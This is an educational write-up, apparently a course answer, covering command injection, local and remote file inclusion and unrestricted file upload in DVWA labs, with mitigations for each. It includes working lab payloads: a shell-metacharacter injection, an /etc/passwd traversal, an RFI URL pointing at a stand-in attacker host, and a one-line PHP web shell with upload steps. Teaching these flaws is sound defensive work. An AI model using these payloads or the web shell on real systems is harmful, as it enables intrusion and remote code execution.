# Q6 – Command Injection, File Inclusion (LFI/RFI) & Unrestricted File Upload

## Overview

These three vulnerabilities share a common root cause: **the application passes user-controlled input into a dangerous operation without sufficient validation or isolation**. All three can lead to **Remote Code Execution (RCE)** or sensitive data disclosure, making them critical findings in DVWA and Metasploitable 2 labs.

---

## 1. Command Injection

### What It Is

Command injection occurs when an application passes **unsafe user-supplied data** (forms, cookies, HTTP headers) to a **system shell**. The attacker appends extra commands using shell metacharacters (`;`, `|`, `&`, `` ` ``, `$()`), and those commands execute with the **privileges of the application process** .

### Why It Is Dangerous

- Commands run with the **application's OS-level privileges**—if the app runs as root or administrator, the attacker gains full server control .
- Attackers can read/modify/delete files, install backdoors, pivot to internal networks, and exfiltrate data.
- OWASP notes that **even when escaping is applied**, an attacker may still influence command behavior (e.g., injecting arguments), so escaping alone is not a reliable defense .

### Payload Example

**Context**: DVWA "Command Injection" page — the input field expects an IP address, and the server runs `ping -c 4 <input>`.

 * 127.0.0.1; whoami


**What happens**: The shell executes `ping -c 4 127.0.0.1` followed by `whoami`. The output of `whoami` (the web server's user) is returned in the response. The semicolon `;` separates two independent commands.

**Other metacharacters**: `|` (pipe), `&&`, `||`, `` ` `` (backticks), `$()`.

### Mitigation

- **Avoid calling OS commands directly**; use built-in language APIs where possible.
- If unavoidable, use **parameterized APIs** (e.g., Java `ProcessBuilder`, Python `subprocess.run` with a list) that separate command from data.
- Apply **strict allow-list validation** on the command name and arguments.
- Run the application with **least privilege** (never root).

---

## 2. File Inclusion (LFI / RFI)

### What It Is

File inclusion vulnerabilities occur when an application uses **user-controllable input as a file path** in `include`, `require`, or similar constructs.

- **LFI (Local File Inclusion)**: The attacker includes a file that **already exists on the server** (e.g., `/etc/passwd`, application configs, logs).
- **RFI (Remote File Inclusion)**: The attacker includes a file **hosted on a remote server they control**, which the vulnerable server fetches and executes.

### Why It Is Dangerous

| Type | Why Dangerous |
| :--- | :--- |
| **LFI** | Directory traversal (`../`) lets attackers read sensitive files (password hashes, config files, private keys). Combined with **log poisoning** or uploaded files, LFI can escalate to **RCE**. |
| **RFI** | The attacker directly causes the server to **include and execute remote malicious code** — **direct RCE**. RFI is typically more severe than LFI. |

### Payload Examples

**Context**: DVWA "File Inclusion" page — URL parameter `page=` controls which file is included.

| Type | Payload | Explanation |
| :--- | :--- | :--- |
| **LFI** | `?page=../../../../etc/passwd` | Traverses up directories to read the system password file |
| **RFI** | `?page=http://attacker.com/shell.txt` | Server includes and executes attacker-hosted script (requires `allow_url_include=On`) |

> **Note**: RFI requires PHP's `allow_url_include` to be enabled, which is off by default in modern PHP. LFI works regardless.

### Mitigation

- **Never** pass user input directly to file-inclusion functions.
- Use a **fixed mapping / allow-list** (e.g., `page=1` → `about.php`, `page=2` → `contact.php`).
- If dynamic inclusion is required, validate against an **explicit allow-list of permitted filenames**.
- Disable `allow_url_include` and `allow_url_fopen` in PHP where not needed.
- Apply **least privilege** to the web server user (cannot read sensitive files).

---

## 3. Unrestricted File Upload

### What It Is

Unrestricted file upload occurs when an application allows users to upload files **without adequately validating** the file's extension, MIME type, or content. Attackers upload a **web shell** (e.g., `.php`, `.jsp`, `.aspx`) into a web-accessible directory and then request it via HTTP to execute commands.

### Why It Is Dangerous

- Uploaded scripts execute with the **web server's user privileges**, enabling **full system compromise** .
- OWASP lists consequences including: **complete system takeover**, file system exhaustion, overwriting critical files, and using the server as a malware/phishing host .
- Even "image-only" uploads can be bypassed via **double extensions** (`shell.php.jpg`), **null bytes** (`shell.php%00.jpg`), **MIME type spoofing**, or **polyglot files** (valid image + valid PHP).

### Payload Example

**Step 1**: Create a file named `shell.php` with the following content:

```php
<?php system($_GET['cmd']); ?>

```

## Step 2: Upload it via the vulnerable upload form (e.g., DVWA "Upload" page at Low security).

## Step 3: Access the uploaded file:

 * http://target/hackable/uploads/shell.php?cmd=id


* The server executes the id command and returns the output — confirming RCE.

## Mitigation
* Allow-list file extensions (.jpg, .png, .pdf) — never use a blacklist (bypassed by php5, phtml, pHp, etc.).

* Validate file content (magic bytes / file signature), not just Content-Type header.

* Rename uploaded files to random names with a safe extension.

* Store uploads outside the web root; serve them via a proxy script.

* Disable script execution in the upload directory (e.g., Nginx: location /uploads { location ~ \.php$ { deny all; } }).

* Set file size limits and scan uploads with antivirus.


## Summary Comparison

| **Vulnerability** | **Core Problem** | **Direct Consequence** | **Key Payload Indicator** |
|---|---|---|---|
| **Command Injection** | User input concatenated into OS command | RCE (application privileges) | `;` `\|` `&` `$()` |
| **LFI** | User input controls include path (local) | File read → possible RCE escalation | `../` directory traversal |
| **RFI** | User input controls include path (remote URL) | Direct RCE | `http://` remote URL |
| **Unrestricted File Upload** | No/bad validation of uploaded file | RCE (web server privileges) | `.php` web shell |


## References
* OWASP – Command Injection

* OWASP – Testing for Command Injection

* OWASP – File Inclusion

* OWASP – Unrestricted File Upload

* PortSwigger – Command Injection

* PortSwigger – File Path Traversal

* PayloadsAllTheThings – File Inclusion

* PayloadsAllTheThings – Upload Insecure Files

* RawSec – Unrestricted File Upload

